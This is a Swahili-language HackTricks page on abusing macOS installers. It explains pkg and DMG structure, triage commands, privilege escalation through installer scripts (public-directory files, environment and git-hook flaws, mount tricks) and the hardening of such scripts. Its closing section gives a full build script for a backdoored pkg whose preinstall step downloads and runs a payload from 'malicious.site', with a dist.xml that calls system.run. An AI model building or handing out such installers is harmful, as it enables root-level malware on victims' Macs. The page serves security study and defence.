# <span class="translation-source-anchor" id="macos-installers-abuse"></span>Matumizi Mabaya ya Visakinishi vya macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Maelezo ya Msingi ya Pkg

Kifurushi cha **usakinishaji** cha macOS (pia hujulikana kama faili la `.pkg`) ni umbizo la faili linalotumiwa na macOS **kusambaza programu**. Faili hizi ni kama **kisanduku chenye kila kitu ambacho programu** inahitaji ili kusakinishwa na kufanya kazi ipasavyo.

Faili ya kifurushi yenyewe ni jalada lenye **mpangilio wa faili na saraka zitakazosakinishwa kwenye** kompyuta lengwa. Linaweza pia kujumuisha **hati za amri** za kutekeleza kazi kabla na baada ya usakinishaji, kama vile kusanidi faili za mipangilio au kufuta matoleo ya zamani ya programu.

### <span class="translation-source-anchor" id="package-structure"></span>Muundo wa Kifurushi

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Usambazaji (xml)**: Mipangilio maalum (kichwa, maandishi ya makaribisho…) na ukaguzi wa hati za amri/usakinishaji
- **PackageInfo (xml)**: Maelezo, mahitaji ya usakinishaji, eneo la usakinishaji, njia za hati za amri za kutekelezwa
- **Orodha ya nyenzo (bom)**: Orodha ya faili za kusakinisha, kusasisha au kuondoa pamoja na ruhusa za faili
- **Data ya usakinishaji (jalada la CPIO lililobanwa kwa gzip)**: Faili zitakazosakinishwa katika `install-location` kutoka kwenye PackageInfo
- **Hati za amri (jalada la CPIO lililobanwa kwa gzip)**: Hati za amri za kabla na baada ya usakinishaji na rasilimali zaidi, zinazotolewa kwenye saraka ya muda ili kutekelezwa.

### <span class="translation-source-anchor" id="decompress"></span>Kufinyua

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Ili kuona yaliyomo kwenye kisakinishi bila kukifinyua mwenyewe, unaweza pia kutumia zana isiyolipishwa ya [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/).

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Njia za mkato za uchunguzi tuli

Ikiwa lengo ni uchanganuzi, jaribu **kuepuka kufungua kifurushi kwa `Installer.app` kwanza**. Baadhi ya vifurushi vinaweza kutekeleza msimbo mara tu Installer inapovifungua (kwa mfano kupitia `system.run()` au programu-jalizi za kisakinishi), kwa hiyo kutoa faili bila muunganisho kwa kawaida ni hatua salama zaidi ya kuanzia.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Maelezo ya Msingi ya DMG

Faili za DMG, au Picha za Diski za Apple, ni umbizo la faili linalotumiwa na macOS ya Apple kwa picha za diski. Faili la DMG kimsingi ni **picha ya diski inayoweza kupachikwa** (lina mfumo wake wa faili) yenye data ghafi ya vitalu ambayo kwa kawaida hubanwa na wakati mwingine husimbwa kwa njia fiche. Unapofungua faili la DMG, macOS **hulipachika kana kwamba ni diski halisi**, na kukuwezesha kufikia yaliyomo.

> [!CAUTION]
> Kumbuka kuwa visakinishi vya **`.dmg`** vinaunga mkono **miundo mingi sana** kiasi kwamba hapo awali baadhi yake zilizokuwa na udhaifu zilitumiwa vibaya kupata **utekelezaji wa msimbo katika kernel**.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Muundo wa Picha ya Diski

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

Mpangilio wa faili la DMG unaweza kutofautiana kulingana na yaliyomo. Hata hivyo, kwa DMG za programu, kwa kawaida hufuata muundo huu:

- Kiwango cha Juu: Huu ndio mzizi wa picha ya diski. Mara nyingi huwa na programu na pengine kiungo cha folda ya Applications.
  - Programu (.app): Hii ndiyo programu yenyewe. Katika macOS, programu kwa kawaida ni kifurushi chenye faili na folda nyingi za kibinafsi zinazounda programu hiyo.
  - Kiungo cha Applications: Hiki ni njia ya mkato ya folda ya Applications katika macOS. Kusudi lake ni kurahisisha usakinishaji wa programu. Unaweza kuburuta faili la .app hadi kwenye njia hii ya mkato ili kusakinisha programu.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Kupanda mamlaka kwa kutumia vibaya kifurushi

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Utekelezaji kutoka kwenye saraka za umma

Ikiwa hati ya kabla au baada ya usakinishaji itatekeleza faili kama vile **`/var/tmp/Installerutil`** na mshambuliaji anaweza kubadilisha faili hiyo, mshambuliaji anaweza kupandisha mamlaka wakati kisakinishi kinapoiendesha. Mazungumzo na maelekezo ya hatua kwa hatua yaliyorejelewa yanaonyesha mifano tofauti ya muundo huu usio salama wa hati za nje.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Hii ni [chaguo la kukokotoa la umma](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg) ambalo visakinishi na visasishaji kadhaa huita ili **kutekeleza kitu kama root**. Chaguo hili la kukokotoa hupokea **njia** ya **faili** ya **kutekeleza** kama kigezo, hata hivyo, ikiwa mshambuliaji angeweza **kurekebisha** faili hii, angeweza **kutumia vibaya** utekelezaji wake kwa mamlaka ya root ili **kupandisha mamlaka**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Kwa maelezo zaidi tazama mazungumzo haya: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Matumizi mabaya ya mazingira na shebang

Hitilafu za kisasa za PackageKit zilionyesha kuwa hati za visakinishi mara nyingi hutekelezwa kama **msimbo unaoaminika wa root** huku muktadha unaodhibitiwa na mshambuliaji ukiwa karibu. Unapokagua vifurushi vya watengenezaji, zingatia hasa:

- Vifasiri vya ganda kama vile `#!/bin/zsh` / `#!/bin/bash`
- Miito kama `sudo -u $USER`, `launchctl asuser`, au mantiki yoyote inayoamini `$USER`, `$HOME`, `PATH`, `TMPDIR`, au njia za faili zinazohusiana
- Vifasiri visivyo vya ganda vinavyoweza kupakia faili za uanzishaji au maktaba zinazodhibitiwa na mtumiaji

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

Kwa hitilafu ya mazingira ya root ya PackageKit ya 2024 (urithi wa `~/.zshenv` / `~/.bash*` wakati wa usakinishaji ulioanzishwa na mtumiaji), angalia [ukurasa wa jumla wa kupandisha mamlaka kwenye macOS](../macos-privilege-escalation.md). Ikiwa kifurushi **kimetiwa saini na Apple**, hitilafu hiyo hiyo ya hati inaweza kuwa **na umuhimu kwa SIP/TCC** kwa sababu `system_installd` inaweza kuwa na `com.apple.rootless.install.heritable`; tazama [ukurasa wa SIP](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Ingizo zenye hali na miito ya kurudi isiyo dhahiri

Usiweke ukaguzi kwenye uwekaji wa amri hasidi ulio wazi pekee. `preinstall`/`postinstall` ya root inaweza kuvuka mpaka wa uaminifu kila inapotumia **hali iliyokuwepo kabla ya usakinishaji**: faili zinazotabirika katika `/tmp` au `/var/tmp`, mti wa usakinishaji uliopo unaoweza kuandikwa na mtumiaji, faili za usanidi, metadata ya hazina, au jina la mtumiaji litakalopitishwa baadaye kwa `chown`.<sup>[[9]](#references)[[10]](#references)</sup>

Dosari mbili za hivi majuzi za visakinishi vya Homebrew zinaonyesha mifano inayoweza kutumika tena:

- **Umiliki unaochaguliwa na mshambuliaji:** ubatilishaji wa mtumiaji wa kifurushi ulisomwa kutoka `/var/tmp/.homebrew_pkg_user.plist` inayotabirika bila kuthibitisha mmiliki wake, hali ya ruhusa, ACL, hali ya kiungo cha mfano, au asili yake. Mtumiaji mwenye mamlaka ya chini angeweza kuchagua akaunti yake mwenyewe, kisha `postinstall` ya root iliyotekelezwa baadaye ingehamisha umiliki wa mti na akiba ya Homebrew kwake, kwa kujumuisha kila kitu ndani yake. Hili lilikuwa dosari ya ugawaji wa mamlaka, si uwekaji wa amri hasidi kwenye ganda.<sup>[[9]](#references)</sup>
- **Kurasa zinazoitwa kutoka kwenye mti uliopo:** `postinstall` ya root iliendesha `git checkout` ndani ya usakinishaji uliowekwa kimakusudi uweze kuandikwa na mtumiaji wake wa kawaida. Kwa hiyo, kuweka faili inayotekelezeka ya `.git/hooks/post-checkout` kuligeuza uboreshaji wa baadaye wa kifurushi kupitia GUI/MDM kuwa utekelezaji wa msimbo kama root. Kwenye njia ya Intel, kuunganisha saraka ya `.git` ya kifurushi na hazina iliyokuwepo pia kulihifadhi hooks zilizoongezwa na mshambuliaji.<sup>[[10]](#references)</sup>

Mbinu ya pili ni rahisi kuiga wakati wa jaribio lililoidhinishwa; kichochezi hutokea tu pale kisakinishi chenye upendeleo kilicho hatarini kinapoendesha baadaye operesheni ya Git inayoweza kuendesha hook.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Panua vifurushi vilivyopachikwa na uweke ramani ya kila chanzo kinachodhibitiwa na mshambuliaji hadi kwenye sehemu ya upendeleo inayotumia data hiyo. Mbali na utekelezaji wa moja kwa moja, tafuta vichanganuzi, mabadiliko ya umiliki na zana zenye mifumo ya programu-jalizi/hook.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Kwa ajili ya kuimarisha usalama, hamishia vipengee vya kuingiza vyenye upendeleo kwenye saraka ya muda inayomilikiwa na root, kisha thibitisha kila njia mara moja kabla ya kuitumia (ni faili ya kawaida, mmiliki/mode inayotarajiwa, haina ACL isiyo salama, na hakuna kupitia viungo vya mfano). Epuka kubadilisha umiliki kwa kujirudia kutoka kwa utambulisho usioaminika. Git inapolazimika kuendeshwa kwenye mti uliokuwepo awali, zima callbacks waziwazi (kwa mfano, `git -c core.hooksPath=/dev/null ...`) au badilisha metadata ya hazina kwa njia ya atomiki kabla ya kuiendesha Git.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Utekelezaji kwa kupachika mfumo wa faili

Kisakinishi kikiandika kwenye `/tmp/fixedname/bla/bla`, inawezekana **kupachika mfumo wa faili** juu ya `/tmp/fixedname` kwa kutumia noowners ili uweze **kurekebisha faili yoyote wakati wa usakinishaji** na kutumia vibaya mchakato wa usakinishaji.

Mfano wa hili ni **CVE-2021-26089** , ambao uliwezesha **kubatilisha hati inayoendeshwa mara kwa mara** ili kupata utekelezaji kama root. Kwa maelezo zaidi, tazama mhadhara: [**OBTS v4.0: "Mlima wa Hitilafu" - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>pkg kama programu hasidi

### <span class="translation-source-anchor" id="empty-payload"></span>Mzigo tupu

Inawezekana tu kutengeneza faili ya **`.pkg`** yenye **hati za kabla na baada ya usakinishaji** , bila mzigo halisi wowote isipokuwa programu hasidi iliyo ndani ya hati hizo.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>JS ndani ya XML ya Distribution

Inawezekana kuongeza tagi za **`<script>`** kwenye faili ya **distribution xml** ya kifurushi, na msimbo huo utatekelezwa na unaweza **kutekeleza amri** kwa kutumia **`system.run`**:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

Katika vifurushi vya distribution, kwa kawaida hili hutegemea faili ya kiwango cha juu ya `Distribution` kuruhusu hati za nje, kwa mfano kwa kutumia `allow-external-scripts="true"`. Kwa hiyo, kukagua tu `preinstall` / `postinstall` hakutoshi: **XML ya Distribution yenyewe** inaweza kuwa na hooks za `installation-check` / `volume-check` na njia za moja kwa moja za utekelezaji wa `system.run()` / `system.runOnce()`.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Kisakinishi kilichowekewa mlango wa nyuma

Kisakinishi hasidi kinachotumia hati na msimbo wa JS ndani ya dist.xml

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [DEF CON 27 - Kufungua Vifurushi: Uchunguzi wa Ndani wa Vifurushi vya Kisakinishi cha MacOS na Kasoro za Kawaida za Usalama](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: "Ulimwengu wa Porini wa Visakinishi vya macOS" - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - Kufungua Vifurushi: Uchunguzi wa Ndani wa Vifurushi vya Kisakinishi cha MacOS](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – Udukuzi wa Red Team kwenye macOS: Kutumia Vibandiko vya Kisakinishi](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: Kupandisha Haki za PackageKit kwenye macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Kuvunja SIP kwa kutumia Vifurushi Vilivyosainiwa na Apple](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: "Mlima wa Hitilafu" - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - Kifo kwa Visakinishi 1000 kwenye macOS na vyote vimeharibika!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Kisakinishi cha Homebrew cha macOS kinaamini plist ya package-user inayodhibitiwa na mtumiaji](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Utekelezaji wa msimbo kama root kupitia hooks za Git kwenye postinstall ya PKG ya macOS](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
